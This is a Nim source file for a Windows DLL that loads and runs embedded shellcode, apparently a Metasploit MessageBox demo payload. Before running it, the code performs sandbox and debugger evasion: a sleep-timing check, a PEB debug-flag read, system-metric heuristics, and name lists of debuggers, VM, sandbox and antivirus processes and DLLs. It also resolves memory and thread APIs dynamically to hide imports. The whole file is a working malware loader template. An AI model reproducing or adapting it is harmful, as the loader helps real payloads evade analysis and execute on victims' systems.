
import winim
import times
import os
    
var shellcode: array[322, byte] = [
    byte 0xfc,0x48,0x81,0xe4,0xf0,0xff,
0xff,0xff,0xe8,0xd0,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52,
0x51,0x56,0x48,0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x3e,0x48,
0x8b,0x52,0x18,0x3e,0x48,0x8b,0x52,0x20,0x3e,0x48,0x8b,0x72,
0x50,0x3e,0x48,0x0f,0xb7,0x4a,0x4a,0x4d,0x31,0xc9,0x48,0x31,
0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0x41,0xc1,0xc9,0x0d,
0x41,0x01,0xc1,0xe2,0xed,0x52,0x41,0x51,0x3e,0x48,0x8b,0x52,
0x20,0x3e,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x3e,0x8b,0x80,0x88,
0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x6f,0x48,0x01,0xd0,0x50,
0x3e,0x8b,0x48,0x18,0x3e,0x44,0x8b,0x40,0x20,0x49,0x01,0xd0,
0xe3,0x5c,0x48,0xff,0xc9,0x3e,0x41,0x8b,0x34,0x88,0x48,0x01,
0xd6,0x4d,0x31,0xc9,0x48,0x31,0xc0,0xac,0x41,0xc1,0xc9,0x0d,
0x41,0x01,0xc1,0x38,0xe0,0x75,0xf1,0x3e,0x4c,0x03,0x4c,0x24,
0x08,0x45,0x39,0xd1,0x75,0xd6,0x58,0x3e,0x44,0x8b,0x40,0x24,
0x49,0x01,0xd0,0x66,0x3e,0x41,0x8b,0x0c,0x48,0x3e,0x44,0x8b,
0x40,0x1c,0x49,0x01,0xd0,0x3e,0x41,0x8b,0x04,0x88,0x48,0x01,
0xd0,0x41,0x58,0x41,0x58,0x5e,0x59,0x5a,0x41,0x58,0x41,0x59,
0x41,0x5a,0x48,0x83,0xec,0x20,0x41,0x52,0xff,0xe0,0x58,0x41,
0x59,0x5a,0x3e,0x48,0x8b,0x12,0xe9,0x49,0xff,0xff,0xff,0x5d,
0x3e,0x48,0x8d,0x8d,0x2a,0x01,0x00,0x00,0x41,0xba,0x4c,0x77,
0x26,0x07,0xff,0xd5,0x49,0xc7,0xc1,0x00,0x00,0x00,0x00,0x3e,
0x48,0x8d,0x95,0x0e,0x01,0x00,0x00,0x3e,0x4c,0x8d,0x85,0x1f,
0x01,0x00,0x00,0x48,0x31,0xc9,0x41,0xba,0x45,0x83,0x56,0x07,
0xff,0xd5,0x48,0x31,0xc9,0x41,0xba,0xf0,0xb5,0xa2,0x56,0xff,
0xd5,0x48,0x65,0x6c,0x6c,0x6f,0x2c,0x20,0x66,0x72,0x6f,0x6d,
0x20,0x4d,0x53,0x46,0x21,0x00,0x4d,0x65,0x73,0x73,0x61,0x67,
0x65,0x42,0x6f,0x78,0x00,0x75,0x73,0x65,0x72,0x33,0x32,0x2e,
0x64,0x6c,0x6c,0x00]


proc iat_VirtualAlloc(kernel32:HMODULE,len:SIZE_T): LPVOID=
  let address_VirtualAlloc = GetProcAddress(kernel32,"VirtualAlloc")
  # pointeur de fonction
  type VirtualAllocFunc = proc(
    address: LPVOID,
    size: SIZE_T,
    allocType:DWORD,
    protect: DWORD
    ): LPVOID {.stdcall.}

  let pointer_VirtualAlloc = cast[VirtualAllocFunc](address_VirtualAlloc)

  let buffer = pointer_VirtualAlloc(nil,len, MEM_COMMIT,PAGE_READWRITE)

  return buffer


proc iat_VirtualProtect(kernel32: HMODULE,mem_allocated: LPVOID,size:SIZE_T,new_protect: DWORD,old_protect: PDWORD ):bool=
  
  let address_virtualProtect = GetProcAddress(kernel32,"VirtualProtect")

  type VirtualProtectFunc = proc(
    address:LPVOID,
    size : SIZE_T,
    allocType:DWORD,
    old_protect:PDWORD): WINBOOL {.stdcall.}

  let pointer_VirtualProtect = cast[VirtualProtectFunc](address_virtualProtect)

  let ret_val= pointer_VirtualProtect(mem_allocated,size,PAGE_EXECUTE_READ, old_protect)
  return ret_val

proc iat_CreateThread(kernel32:HMODULE,threadId:LPDWORD,mem_allocated:LPTHREAD_START_ROUTINE) : HANDLE = 
  let address_CreateThread = GetProcAddress(kernel32,"CreateThread")

  type CreateThreadFunc = proc(
    security_attribute: LPSECURITY_ATTRIBUTES,
    size: SIZE_T,
    start_address: LPTHREAD_START_ROUTINE,
    parameter: LPVOID,
    flags: DWORD,
    lpThreadId: LPDWORD
  ): HANDLE {.stdcall.}
  let pointer_createThread = cast[CreateThreadFunc](address_CreateThread)

  let handle = pointer_createThread(
  nil,
  0,
  mem_allocated,
  nil,
  0,
  threadId
  )

  return handle



proc isProcessRunning(target: string): bool=
  var pe : PROCESSENTRY32
  pe.dwsize = sizeof(PROCESSENTRY32).DWORD
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0)

  if snapshot == INVALID_HANDLE_VALUE:
    return false

  var hasEntry = Process32First(snapshot,addr pe)

  while hasEntry:
    let procName = $cast[cstring](addr pe.szExeFile[0])
    if procName == target:
      CloseHandle(snapshot)
      return true
    hasEntry = Process32Next(snapshot,addr pe)
    CloseHandle(snapshot)
  return false

proc is_system_metric_normal(): bool =
  var suspicious_score = 0

  let mouseButtons = GetSystemMetrics(SM_CMOUSEBUTTONS)
  let sceenNumber = GetSystemMetrics(SM_CMONITORS)
  let widthDesktopSize = GetSystemMetrics(SM_CXVIRTUALSCREEN)
  let heightDesktopSize = GetSystemMetrics(SM_CYVIRTUALSCREEN)
  let debug = GetSystemMetrics(SM_DEBUG)

  if mouseButtons == 0:
    echo "hello from sandbox"
    quit(0)

  if debug == 1:
    suspicious_score.inc()

  if mouseButtons > 5:
    suspicious_score.inc()

  if sceenNumber == 1:
    suspicious_score.inc()

  if (widthDesktopSize == 1024 and heightDesktopSize == 768) or (widthDesktopSize == 1280 and heightDesktopSize == 1024):
    suspicious_score.inc()

  if suspicious_score >= 3:
    echo "suspicious score > 2"
    quit(0)
    
    return false
  echo mouseButtons
  echo sceenNumber
  echo widthDesktopSize
  echo heightDesktopSize
  return true

proc is_debbuging_process_present():bool=

  let procs = [
  "ollydbg.exe",          # OllyDbg (Débogueur 32-bit)
  "x64dbg.exe",           # x64dbg (Débogueur 64-bit)
  "x32dbg.exe",           # x32dbg (Version 32-bit de x64dbg)
  "immdbg.exe",           # Immunity Debugger
  "windbg.exe",           # WinDbg (Microsoft Debugger)
  "devenv.exe",           # Visual Studio Debugger
  "vsdbg.exe",            # Visual Studio Debugger (Debugger pour .NET Core)
  "idag.exe",             # IDA Pro (Outil d'ingénierie inverse)
  "idaq.exe",             # IDA Pro (Version 64-bit)
  "procdump.exe",         # ProcDump (Outil de capture de dump pour le débogage)
  "immunitydbg.exe",      # Immunity Debugger (Autre version)
  "sandboxie.exe",        # Sandboxie (Outil de sandboxing populaire)
  "SandboxieD.exe",       # Sandboxie (Démon du service Sandboxie)
  "vmware.exe",           # VMware (Machine virtuelle)
  "vmware-vmx.exe",       # VMware (Processus de la machine virtuelle)
  "VirtualBox.exe",       # VirtualBox (Machine virtuelle)
  "VBoxHeadless.exe",     # VirtualBox (Mode sans tête pour exécution dans VM)
  "VBoxSVC.exe",          # VirtualBox (Service de VirtualBox)
  "VBoxService.exe",      # VirtualBox (Service de la machine virtuelle)
  "cuckoo.py",            # Cuckoo Sandbox (outil d'analyse automatisée de malwares)
  "cuckoo.exe",           # Cuckoo Sandbox (Exécutable sur Windows)
  "fireeye.exe",          # FireEye (Solution de sécurité, analyse de malwares)
  "detox.exe",            # Detox (Outil d'analyse de malware dans certaines sandboxes)
  "WindowsSandbox.exe"    # Windows Sandbox (Sandboxing native sur Windows)
  ]

  for proc_name in procs:
    if isProcessRunning(proc_name):
      return true
  return false

proc is_debbuging_dll_present():bool =

  let dlls = [
  "ollydbg.dll",        
  "x64dbg.dll",
  "dbghelp.dll",     
  "ida.dll",         
  "idag.exe",        
  "immunitydbg.dll", 
  "ghidra.dll",      
  "x32dbg.dll",
  "avastui.dll",     
  "kaspersky_filter.dll",   
  "peid.dll",        
  "ollydbg.dll",   
  "vmware.dll",      
  "vmhgfs.dll",      
  "VBoxRT.dll",      
  "VBoxUVM.dll"      
  ]


  for dll in dlls:
    if GetModuleHandle(dll) != 0 :
      return true
  return false

proc is_debbuging_check_PEB():bool {.asmNoStackFrame} =
    asm """
    .intel_syntax noprefix
    mov rax, gs:[0x60]
    movzx rax, byte ptr [rax+2]
		.att_syntax
    ret
    """


proc check_debbuging():bool=
  var is_debbuging: bool

  if (is_debbuging_check_PEB()):
    echo "you need to go deeper"
    quit(0)
  else :
    echo "not debug"
  if is_debbuging_dll_present():
    echo "you need to go deeper"
    quit(0)

  if not is_system_metric_normal():
    echo "sandbox flag"


  if is_debbuging_process_present():
    echo "sandbox or anti debug flag"
    quit(0)
  echo "est"
  return true

proc NimMain() {.cdecl, importc.}

proc Test(){.stdcall, exportc, dynlib.}=
  let time_to_wait = 2.0
  let start = epochTime()
  sleep(int(time_to_wait * 1000))
  let now = epochTime()
  if now - start < time_to_wait:
    quit(0)
  discard check_debbuging()

  let kernel32 = LoadLibraryA("kernel32.dll")
  let allocated = iat_VirtualAlloc(kernel32,shellcode.len)

  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)
  var oldProtect: DWORD

  let iat_protect = iat_VirtualProtect(kernel32,allocated,shellcode.len,PAGE_EXECUTE_READ, addr old_protect)

  if iat_protect == 0 :
    quit(0)

  var threadId: DWORD
  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))

  if thread == 0:
    echo "thread creation failed"
  discard WaitForSingleObject(thread,INFINITE)
  discard CloseHandle(thread)
  
proc DllMain(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): BOOL {.stdcall, exportc, dynlib.} =
  if fdwReason == DLL_PROCESS_ATTACH:
    NimMain()
  
  return true
